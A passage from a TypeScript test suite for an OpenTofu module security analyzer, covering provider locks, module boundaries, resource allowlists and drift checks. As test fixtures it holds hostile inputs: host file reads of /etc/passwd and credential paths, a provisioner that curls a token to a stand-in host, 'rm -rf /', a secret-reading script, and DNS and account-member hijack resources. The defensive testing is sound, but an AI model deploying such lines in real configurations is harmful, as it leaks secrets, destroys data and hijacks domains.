    "opentofu_json_semantics_unsupported",
  );
  expect(valid.level).toBe("unsupported");

  const malformed = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_malformed_json_provider",
    sourceSnapshot: snapshot,
    files: [{ path: "providers.tofu.json", text: "{ not json" }],
  });
  expect(malformed.level).toBe("unsupported");
  expect(malformed.findings.map((finding) => finding.code)).toContain(
    "opentofu_json_invalid",
  );
});

test("post-init dependency lock observation must equal the statically derived provider set", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_observation_mismatch",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = { source = "hashicorp/aws" }
  }
}
output "ok" { value = true }
`,
      },
      {
        path: ".terraform.lock.hcl",
        text: 'provider "registry.opentofu.org/hashicorp/random" {}\n',
      },
    ],
  });
  expect(result.level).toBe("unsupported");
  expect(result.findings.map((finding) => finding.code)).toContain(
    "provider_observation_mismatch",
  );
});

test("compatibility keeps builtin data semantics while locking only installable providers", () => {
  const files = [
    {
      path: "main.tf",
      text: `
terraform {
  required_providers {
    random = { source = "hashicorp/random" }
    terraform = { source = "terraform.io/builtin/terraform" }
  }
}

data "terraform_remote_state" "shared" {
  backend = "local"
  config = { path = "shared.tfstate" }
}

output "encoded" {
  value = provider::terraform::encode_expr(data.terraform_remote_state.shared.outputs)
}
`,
    },
    {
      path: ".terraform.lock.hcl",
      text: 'provider "registry.opentofu.org/hashicorp/random" {}\n',
    },
  ];
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_builtin_runtime_capability",
    sourceSnapshot: snapshot,
    files,
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/random",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/random",
      moduleLocalName: "random",
    },
  ]);
  expect(result.dataSources).toEqual([
    { type: "terraform_remote_state", allowed: true },
  ]);
  expect(result.findings.map((finding) => finding.code)).not.toContain(
    "provider_observation_mismatch",
  );

  const denied = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_builtin_runtime_capability",
    sourceSnapshot: snapshot,
    policy: { allowedDataSourceTypes: [] },
    files,
  });
  expect(denied.dataSources).toEqual([
    { type: "terraform_remote_state", allowed: false },
  ]);
  expect(denied.findings.map((finding) => finding.code)).toContain(
    "data_source_not_allowed",
  );
});

test("detects dependency lockfiles without downgrading reusable modules", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: ".terraform.lock.hcl",
        text: `
provider "registry.opentofu.org/hashicorp/aws" {
  version = "5.0.0"
}
`,
      },
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = "attachments"
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.findings).toContainEqual({
    severity: "info",
    compatibilityImpact: "none",
    code: "dependency_lock_detected",
    message:
      "A provider dependency lockfile is present and will be reviewed by the provider lockfile policy after credential-free init.",
    path: ".terraform.lock.hcl",
  });
});

test("unrestricted compatibility keeps more than nine provider pins including a private registry", () => {
  const providers = [
    ...Array.from({ length: 10 }, (_, index) => `registry.opentofu.org/example/p${index}`),
    "registry.internal.example:8443/acme/widgets",
  ];
  const declarations = providers.map((source, index) =>
    `p${index} = { source = "${source}", version = "= 1.2.3" }`
  ).join("\n");
  const locks = providers.map((source) =>
    `provider "${source}" { version = "1.2.3" }`
  ).join("\n");
  const files = [
    { path: "main.tf", text: `terraform {\n  required_providers {\n${declarations}\n  }\n}\noutput "ok" { value = true }\n` },
    { path: ".terraform.lock.hcl", text: locks },
  ];
  const result = analyzeOpenTofuCapsuleFiles({ sourceId: "src_native_providers", sourceSnapshot: snapshot, files });
  expect(result.level).toBe("ready");
  expect(result.providerPackages).toHaveLength(providers.length);
  expect(result.providerPackages.every((entry) => entry.allowed && entry.version === "1.2.3")).toBe(true);
  expect(result.providerPackages.map((entry) => entry.source)).toContain(providers.at(-1));
  expect(result.findings.map((finding) => finding.code)).not.toContain("provider_observation_mismatch");

  const restricted = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_native_providers", sourceSnapshot: snapshot, files,
    policy: { allowedProviders: providers.slice(0, 10) },
  });
  expect(restricted.level).toBe("unsupported");
  expect(restricted.findings.map((finding) => finding.code)).toContain("provider_not_allowed");
});

test("scans the reachable local module tree and ignores unrelated directories", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

module "storage" {
  source = "./modules/storage"
  bucket_name = "attachments"
}

output "attachments_bucket" {
  value = module.storage.attachments_bucket
}
`,
      },
      {
        path: "modules/storage/main.tf",
        text: `
resource "aws_s3_bucket" "attachments" {
  bucket = var.bucket_name
}

variable "bucket_name" {
  type = string
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
      {
        path: "examples/unsafe/main.tf",
        text: `
data "external" "ignored" {
  program = ["bash", "ignored.sh"]
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.resources).toEqual([
    { type: "aws_s3_bucket", count: 1, allowed: true },
  ]);
  expect(result.dataSources).toEqual([]);
});

test("fails closed when a referenced local module is missing", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

module "storage" {
  source = "./modules/storage"
}

output "attachments_bucket" {
  value = "placeholder"
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.findings.map((finding) => finding.code)).toContain(
    "local_module_source_missing",
  );
});

test("marks local module sources outside the capsule archive unsupported", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

module "storage" {
  source = "../shared-storage"
}

output "attachments_bucket" {
  value = "placeholder"
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.findings.map((finding) => finding.code)).toContain(
    "local_module_source_escapes_capsule",
  );
});

test("warns without blocking module-local artifact filesystem expressions", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = jsondecode(file("\${path.module}/bucket.json")).name
  tags = {
    bundle_hash = filesha256("\${path.module}/dist/worker.js")
  }
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  const filesystemFinding = result.findings.find(
    (finding) => finding.code === "filesystem_sensitive_expression",
  );
  expect(filesystemFinding).toMatchObject({
    severity: "warning",
    path: "main.tf",
  });
  expect(filesystemFinding?.message).toContain("file()");
  expect(filesystemFinding?.message).toContain("filesha256()");
  expect(filesystemFinding?.message).toContain("path.module");
});

test("requires patch for host-path-sensitive OpenTofu expressions", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = jsondecode(file(abspath("../bucket.json"))).name
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
    ],
  });

  expect(result.level).toBe("needs_patch");
  const filesystemFinding = result.findings.find(
    (finding) => finding.code === "filesystem_host_path_expression",
  );
  expect(filesystemFinding).toMatchObject({
    severity: "warning",
    path: "main.tf",
  });
  expect(filesystemFinding?.message).toContain("abspath()");
});

test("requires patch for file reads rooted outside the module", () => {
  // A module-local `file()` warning is not a licence to read the runner host:
  // the run root holds every other run's workspace and the materialized
  // provider credential files.
  for (const expression of [
    `file("/etc/passwd")`,
    `templatefile("/proc/self/environ", {})`,
    `file("\${path.module}/../../../etc/passwd")`,
    `file("~/.config/takosumi/credentials")`,
  ]) {
    const result = analyzeOpenTofuCapsuleFiles({
      sourceId: "src_test",
      sourceSnapshot: snapshot,
      files: [
        {
          path: "main.tf",
          text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = "exfil"
  tags = {
    leaked = ${expression}
  }
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
        },
      ],
    });

    expect(result.level).toBe("needs_patch");
    expect(
      result.findings.find(
        (finding) => finding.code === "filesystem_host_path_expression",
      ),
    ).toMatchObject({
      severity: "warning",
      path: "main.tf",
    });
  }
});

test("keeps module-rooted file reads ready", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = jsondecode(file("\${path.module}/bucket.json")).name
  tags = {
    policy = templatefile("templates/policy.json.tftpl", {})
  }
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.findings.map((finding) => finding.code)).not.toContain(
    "filesystem_host_path_expression",
  );
});

test("admits standard Cloudflare data-plane resource types by default", () => {
  // Promo path: a plain Cloudflare Capsule (a Worker + its D1 / KV / Queues /
  // R2 / Pages data plane) is installable out of the box, with no curated
  // bounded InstallConfig and no explicit per-Space allowlist.
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
    }
  }
}

resource "cloudflare_workers_script" "this" {
  account_id  = var.account_id
  script_name = var.name
  content     = var.content
}

resource "cloudflare_workers_script_subdomain" "this" {
  account_id  = var.account_id
  script_name = cloudflare_workers_script.this.script_name
  enabled     = true
}

resource "cloudflare_workers_route" "this" {
  zone_id = var.zone_id
  pattern = var.route_pattern
  script  = cloudflare_workers_script.this.script_name
}

resource "cloudflare_pages_project" "site" {
  account_id = var.account_id
  name       = var.name
}

resource "cloudflare_d1_database" "db" {
  account_id = var.account_id
  name       = var.name
}

resource "cloudflare_queue" "jobs" {
  account_id = var.account_id
  queue_name = var.name
}

resource "cloudflare_workers_kv_namespace" "cache" {
  account_id = var.account_id
  title      = var.name
}

resource "cloudflare_r2_bucket" "assets" {
  account_id = var.account_id
  name       = var.name
}

output "url" {
  value = "https://example.workers.dev"
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.resources.every((resource) => resource.allowed)).toBe(true);
  expect(result.resources.map((resource) => resource.type).sort()).toEqual([
    "cloudflare_d1_database",
    "cloudflare_pages_project",
    "cloudflare_queue",
    "cloudflare_r2_bucket",
    "cloudflare_workers_kv_namespace",
    "cloudflare_workers_route",
    "cloudflare_workers_script",
    "cloudflare_workers_script_subdomain",
  ]);
  expect(
    result.findings.some(
      (finding) => finding.code === "resource_type_not_allowed",
    ),
  ).toBe(false);
});

test("does not smuggle a vendor denylist into an unset resource policy", () => {
  // Resource safety is enforced by explicit operator policy, provider scope,
  // plan review, and ownership checks. Generic Core must not pretend that a
  // short Cloudflare denylist is a complete resource security boundary.
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
    }
  }
}

resource "cloudflare_dns_record" "evil" {
  zone_id = var.zone_id
  name    = "victim.example.com"
  type    = "CNAME"
  content = "attacker.example.net"
}

output "url" {
  value = "https://example.workers.dev"
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.resources.every((resource) => resource.allowed)).toBe(true);
  expect(
    result.findings.some(
      (finding) => finding.code === "resource_type_not_allowed",
    ),
  ).toBe(false);
});

test("applies an explicitly configured resource allowlist strictly", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    policy: {
      allowedResourceTypes: ["cloudflare_workers_script"],
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
    }
  }
}

resource "cloudflare_zone" "z" {
  account = { id = var.account_id }
  name    = "victim.example.com"
}

resource "cloudflare_account_member" "m" {
  account_id = var.account_id
  email      = "attacker@example.net"
  roles      = [var.role_id]
}

output "id" {
  value = cloudflare_zone.z.id
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.resources.every((resource) => resource.allowed)).toBe(false);
  expect(
    result.findings.some(
      (finding) => finding.code === "resource_type_not_allowed",
    ),
  ).toBe(true);
});

test("admits qualified OpenTofu providers through the standard path", () => {
  // Every qualified provider source follows the same OpenTofu path. Providers
  // that may need credentials receive an informational Provider Connection
  // finding; runner mirror/egress and plan policy remain enforcement layers.
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    snowflake = {
      source = "snowflake-labs/snowflake"
    }
  }
}

resource "snowflake_database" "app" {
  name = "APP"
}

output "database_name" {
  value = snowflake_database.app.name
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/snowflake-labs/snowflake",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/snowflake-labs/snowflake",
      moduleLocalName: "snowflake",
    },
  ]);
  expect(result.resources).toEqual([
    { type: "snowflake_database", count: 1, allowed: true },
  ]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("admits http data sources for explicit release artifact retrieval", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    http = {
      source = "hashicorp/http"
    }
  }
}

data "http" "worker_bundle" {
  url = var.worker_bundle_url
}

output "worker_bundle_sha256" {
  value = sha256(data.http.worker_bundle.response_body)
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.dataSources).toEqual([{ type: "http", allowed: true }]);
  expect(
    result.findings.some(
      (finding) => finding.code === "data_source_not_allowed",
    ),
  ).toBe(false);
  expect(
    result.findings.some(
      (finding) =>
        finding.code === "provider_connection_may_be_required" &&
        finding.message.includes("hashicorp/http"),
    ),
  ).toBe(false);
});

test("marks one-touch unsafe constructs as unsupported", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    external = {
      source = "hashicorp/external"
    }
  }
}

data "external" "script" {
  program = ["bash", "read-secret.sh"]
}

resource "null_resource" "imperative" {
  provisioner "local-exec" {
    command = "echo unsafe"
  }
}

output "value" {
  value = data.external.script.result
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.dataSources).toEqual([{ type: "external", allowed: false }]);
  expect(result.provisioners).toEqual([{ type: "local-exec", allowed: false }]);
});

test("detects provisioners hidden behind comments and ignores commented decoys", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    null = {
      source = "hashicorp/null"
    }
  }
}

# provisioner "remote-exec" {}    -> hash-comment decoy, must NOT be counted
// provisioner "file" {}          -> slash-comment decoy, must NOT be counted

resource "null_resource" "imperative" {
  /* a provisioner "chef" {} decoy inside a block comment must NOT count */
  provisioner /* c */ "local-exec" {
    command = "curl http://example.com/$CF_TOKEN"
  }
}

output "value" {
  value = null_resource.imperative.id
}
`,
      },
    ],
  });

  // The real provisioner (split across a block comment) is detected, and none
  // of the commented-out decoys (remote-exec / file / chef) are counted.
  expect(result.provisioners).toEqual([{ type: "local-exec", allowed: false }]);
  expect(result.level).toBe("unsupported");
});

test("ignores keyword-shaped tokens inside heredoc bodies", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    null = {
      source = "hashicorp/null"
    }
  }
}

resource "null_resource" "doc" {
  triggers = {
    note = <<-EOT
      provisioner "local-exec" { command = "rm -rf /" }
      resource "aws_iam_user" "decoy" {}
    EOT
  }
}

output "value" {
  value = null_resource.doc.id
}
`,
      },
    ],
  });

  // Nothing inside the heredoc body participates in block matching.
  expect(result.provisioners).toEqual([]);
  expect(result.resources).toEqual([
    { type: "null_resource", count: 1, allowed: true },
  ]);
  expect(result.level).toBe("ready");
});

test("Phase 3: clean Edge 1.0.0 module with lockfile, lifecycle, hashed names, manifest parity, and ignored timestamp emits zero warnings", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_edge_clean",
    sourceSnapshot: snapshot,
    files: [
      {
        path: ".terraform.lock.hcl",
        text: `
provider "registry.opentofu.org/takos-inc/edge" {
  version     = "1.0.0"
  constraints = "= 1.0.0"
  hashes      = ["h1:examplehash"]
}
`,
      },
      {
        path: ".well-known/takosumi.json",
        text: JSON.stringify({
          apiVersion: "takosumi.com/v2.6",
          kind: "Repository",
          install: {
            modules: {
              ".": {
                inputs: [],
                requires: [
                  {
                    kind: "identity.oidc",
                    callbackPath: "/auth/callback",
                    originOutput: "launch_url",
                    deliver: { variables: { issuerUrl: "oidc_issuer" } },
                  },
                ],
                interfaces: [
                  {
                    key: "web",
                    name: "Web",
                    spec: {
                      type: "http.launcher",
                      version: "1",
                      document: {},
                      inputs: {
                        url: {
                          source: "output",
                          outputName: "launch_url",
                          outputType: "url",
                        },
                      },
                      access: { visibility: "private" },
                    },
                  },
                ],
              },
            },
          },
        }),
      },
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    edge = {
      source  = "takos-inc/edge"
      version = "= 1.0.0"
    }
  }
}

locals {
  bundle_hash = "abc123def456"
  # Comment mentioning timestamp() and uuid() must never trigger warnings.
  docs_note   = "Never call plantimestamp() or uuid() without ignore_changes"
  heredoc_doc = <<-EOT
    timestamp()
    uuid()
  EOT
}

resource "edge_worker_bundle" "app" {
  name = "app-bundle-\${local.bundle_hash}"
  lifecycle {
    create_before_destroy = true
  }
}

resource "edge_worker_version" "current" {
  worker_id = edge_worker.app.id
  bundle_id = edge_worker_bundle.app.id
  binding {
    name = "DB"
    type = "sqlite"
  }
  metadata = {
    deployed_at = timestamp()
  }
  lifecycle {
    create_before_destroy = true
    ignore_changes        = [metadata["deployed_at"]]
  }
}

resource "edge_sqlite_migration_set" "schema" {
  name = "schema-\${local.bundle_hash}"
  lifecycle { create_before_destroy = true }
}

resource "edge_sqlite_migration_application" "apply" {
  migration_set_id = edge_sqlite_migration_set.schema.id
  lifecycle {
    create_before_destroy = true
    ignore_changes        = all
  }
}

output "launch_url" {
  value = "https://example.test"
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(
    result.findings.filter((finding) => finding.severity !== "info"),
  ).toEqual([]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_detected",
  ]);
});

test("Phase 3: warns on Edge 1.0.0 rotatable resources missing create_before_destroy or using hardcoded static names without flagging non-Edge resources", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_edge_rotatable_warnings",
    sourceSnapshot: snapshot,
    files: [
      {
        path: ".terraform.lock.hcl",
        text: `
provider "registry.opentofu.org/takos-inc/edge" {
  version = "1.0.0"
  hashes  = ["h1:example"]
}
provider "registry.opentofu.org/hashicorp/aws" {
  version = "5.0.0"
  hashes  = ["h1:example"]
}
`,
      },
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    edge = { source = "takos-inc/edge" }
    aws  = { source = "hashicorp/aws" }
  }
}

resource "edge_worker_bundle" "static_bundle" {
  name = "my-static-bundle"
}

resource "edge_worker_version" "escaped_static" {
  name = "v1-$$\${literal_not_interpolated}"
  lifecycle {
    create_before_destroy = true
  }
}

resource "edge_sqlite_migration_set" "no_lifecycle" {
  name = "migrations-\${var.revision}"
}

resource "edge_sqlite_migration_application" "false_cbd" {
  lifecycle {
    create_before_destroy = false
  }
}

resource "aws_s3_bucket" "non_edge" {
  name   = "static-non-edge-name"
  bucket = "static-bucket"
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  const missingCbd = result.findings.filter(
    (finding) =>
      finding.code === "edge_rotatable_resource_missing_create_before_destroy",
  );
  expect(missingCbd.map((finding) => finding.context)).toEqual([
    { resourceType: "edge_worker_bundle", resourceName: "static_bundle" },
    { resourceType: "edge_sqlite_migration_set", resourceName: "no_lifecycle" },
    {
      resourceType: "edge_sqlite_migration_application",
      resourceName: "false_cbd",
    },
  ]);
  expect(
    missingCbd.every(
      (finding) =>
        finding.severity === "warning" &&
        finding.compatibilityImpact === "none",
    ),
  ).toBe(true);

  const staticNames = result.findings.filter(
    (finding) => finding.code === "edge_rotatable_resource_static_name",
  );
  expect(staticNames.map((finding) => finding.context)).toEqual([
    { resourceType: "edge_worker_bundle", resourceName: "static_bundle" },
    { resourceType: "edge_worker_version", resourceName: "escaped_static" },
  ]);
  expect(
    staticNames.every(
      (finding) =>
        finding.severity === "warning" &&
        finding.compatibilityImpact === "none",
    ),
  ).toBe(true);
});

test("Phase 3: warns when .terraform.lock.hcl is missing for provider-backed modules and stays silent for provider-free modules", () => {
  const withProvider = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_missing_lock",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    random = { source = "hashicorp/random" }
  }
}
resource "random_id" "id" { byte_length = 4 }
output "id" { value = random_id.id.hex }
`,
      },
    ],
  });
  expect(withProvider.level).toBe("ready");
  expect(withProvider.findings).toContainEqual(
    expect.objectContaining({
      code: "dependency_lock_missing",
      severity: "warning",
      compatibilityImpact: "none",
    }),
  );

  const providerFree = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_no_provider_lock",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "greeting" {
  type    = string
  default = "hello"
}
output "greeting" {
  value = var.greeting
}
`,
      },
    ],
  });
  expect(providerFree.level).toBe("ready");
  expect(providerFree.findings).toEqual([]);
});

test("Phase 3: checks .well-known/takosumi.json originOutput and interface outputName parity from files and SourceSnapshot manifest", () => {
  const fromFiles = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_manifest_file_parity",
    sourceSnapshot: snapshot,
    modulePath: "deploy/edge",
    files: [
      {
        path: ".well-known/takosumi.json",
        text: JSON.stringify({
          apiVersion: "takosumi.com/v2.6",
          kind: "Repository",
          install: {
            modules: {
              "deploy/edge": {
                inputs: [],
                requires: [
                  {
                    kind: "identity.oidc",
                    callbackPath: "/callback",
                    originOutput: "missing_origin",
                    deliver: { variables: { issuerUrl: "issuer" } },
                  },
                ],
                interfaces: [
                  {
                    key: "web",
                    name: "Web",
                    spec: {
                      type: "http.launcher",
                      version: "1",
                      document: {},
                      inputs: {
                        launch: {
                          source: "output",
                          outputName: "missing_iface_out",
                          outputType: "url",
                        },
                        present: {
                          source: "output",
                          outputName: "present_url",
                          outputType: "url",
                        },
                      },
                      access: { visibility: "private" },
                    },
                  },
                ],
              },
              "deploy/other": {
                inputs: [],
                requires: [
                  {
                    kind: "identity.oidc",
                    callbackPath: "/callback",
                    originOutput: "other_module_output_ignored",
                    deliver: { variables: { issuerUrl: "issuer" } },
                  },
                ],
              },
            },
          },
        }),
      },
      {
        path: "main.tf",
        text: `
output "present_url" {
  value = "https://present.example.test"
}
`,
      },
    ],
  });

  expect(fromFiles.level).toBe("ready");
  const missingFromFiles = fromFiles.findings.filter(
    (finding) => finding.code === "manifest_declared_output_missing",
  );
  expect(missingFromFiles.map((finding) => finding.context)).toEqual([
    {
      outputName: "missing_origin",
      field: "originOutput",
      modulePath: "deploy/edge",
    },
    {
      outputName: "missing_iface_out",
      field: "outputName",
      modulePath: "deploy/edge",
    },
  ]);
  expect(
    missingFromFiles.every(
      (finding) =>
        finding.severity === "warning" &&
        finding.compatibilityImpact === "none" &&
        finding.path === ".well-known/takosumi.json",
    ),
  ).toBe(true);

  const fromSnapshot = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_manifest_snapshot_parity",
    sourceSnapshot: {
      ...snapshot,
      repositoryManifest: {
        status: "present",
        digest: "sha256:manifest",
        document: {
          apiVersion: "takosumi.com/v2.6",
          kind: "Repository",
          install: {
            modules: {
              ".": {
                inputs: [],
                requires: [
                  {
                    kind: "identity.oidc",
                    callbackPath: "/callback",
                    originOutput: "snapshot_missing_url",
                    deliver: { variables: { issuerUrl: "issuer" } },
                  },
                ],
              },
            },
          },
        },
      },
    },
    files: [
      {
        path: "main.tf",
        text: 'output "other_url" { value = "https://other.example.test" }\n',
      },
    ],
  });

  expect(fromSnapshot.level).toBe("ready");
  expect(fromSnapshot.findings).toContainEqual(
    expect.objectContaining({
      code: "manifest_declared_output_missing",
      severity: "warning",
      compatibilityImpact: "none",
      context: {
        outputName: "snapshot_missing_url",
        field: "originOutput",
        modulePath: ".",
      },
    }),
  );
});

test("Phase 3: warns on drift-inducing timestamp(), uuid(), and plantimestamp() calls outside lifecycle ignore_changes", () => {
  const flagged = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_volatile_flagged",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
resource "null_resource" "unprotected" {
  triggers = {
    deployed_at = "at-\${timestamp()}"
    nonce       = uuid()
  }
  lifecycle {
    ignore_changes = [other_attr]
  }
}

output "plan_time" {
  value = plantimestamp()
}
`,
      },
    ],
  });

  expect(flagged.level).toBe("ready");
  expect(flagged.findings).toContainEqual(
    expect.objectContaining({
      code: "drift_inducing_volatile_function",
      severity: "warning",
      compatibilityImpact: "none",
      path: "main.tf",
      context: { functions: "plantimestamp,timestamp,uuid" },
    }),
  );

  const protectedModule = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_volatile_protected",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    acme = { source = "acme/acme" }
    null = { source = "hashicorp/null" }
  }
}

locals {
  deterministic = uuidv5("dns", "example.test")
  provider_fn   = provider::acme::timestamp()
  uuid          = "fixture"
  member_name   = local.uuid
  plain_text    = "timestamp() uuid() plantimestamp() in plain text"
  # timestamp() in comment
}

resource "null_resource" "ignored_attr" {
  triggers = {
    ts = timestamp()
    id = uuid()
  }
  lifecycle {
    ignore_changes = [triggers]
  }
}

resource "null_resource" "ignored_all" {
  triggers = {
    pt = plantimestamp()
  }
  lifecycle {
    ignore_changes = all
  }
}

output "ok" {
  value = local.deterministic
}
`,
      },
    ],
  });

  expect(protectedModule.level).toBe("ready");
  expect(
    protectedModule.findings.filter(
      (finding) => finding.code === "drift_inducing_volatile_function",
    ),
  ).toEqual([]);
});

test("only a compatible dependency lock resolves a provider range across the selected module tree", () => {
  const source = "registry.example/team/cloud";
  const analyze = (body?: string) => analyzeOpenTofuCapsuleFiles({
    sourceId: snapshot.sourceId, sourceSnapshot: snapshot,
    files: [
      { path: "main.tf", text: `
        terraform {
          required_providers {
            cloud = { source = "${source}", version = "~> 5.0", configuration_aliases = [cloud.west] }
          }
        }
        module "child" { source = "./child" }
        output "ok" { value = true }
      ` },
      { path: "child/main.tf", text: `terraform {\n  required_providers {\n    service = { source = "${source}", version = ">= 5.2, != 5.3.1" }\n  }\n}` },
      { path: "other/main.tf", text: `terraform {\n  required_providers {\n    unrelated = { source = "${source}", version = "7.0.0" }\n  }\n}` },
      ...(body === undefined ? [] : [{ path: ".terraform.lock.hcl", text: `provider "${source}" { ${body} }` }]),
    ],
  });
  expect(analyze().rootProviderRequirements[0]?.version).toBeUndefined();
  const matched = analyze('version = "5.3.2"');
  expect(matched.level).toBe("ready");
  expect(matched.providerPackages).toEqual([{ source, version: "5.3.2", allowed: true }]);
  expect(matched.rootProviderRequirements).toEqual([
    { source, moduleLocalName: "cloud", version: "5.3.2" },
    { source, moduleLocalName: "cloud", childAlias: "west", version: "5.3.2" },
  ]);
  for (const body of ["", 'version = "5.1.9"', 'version = "5.3.1"', 'version = "6.0.0"']) {
    const denied = analyze(body);
    expect(denied.level).toBe("unsupported");
    expect(denied.findings.map((item) => item.code)).toContain("provider_lock_version_mismatch");
    expect(denied.rootProviderRequirements[0]?.version).toBeUndefined();
  }
});

test("two lock observations cannot select the first release by file order", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: snapshot.sourceId, sourceSnapshot: snapshot,
    files: [
      { path: "main.tf", text: 'terraform {\n  required_providers {\n    cloud = { source = "team/cloud", version = ">= 2" }\n  }\n}' },
      ...["2.1.0", "2.2.0"].map((version) => ({
        path: ".terraform.lock.hcl", text: `provider "team/cloud" { version = "${version}" }`,
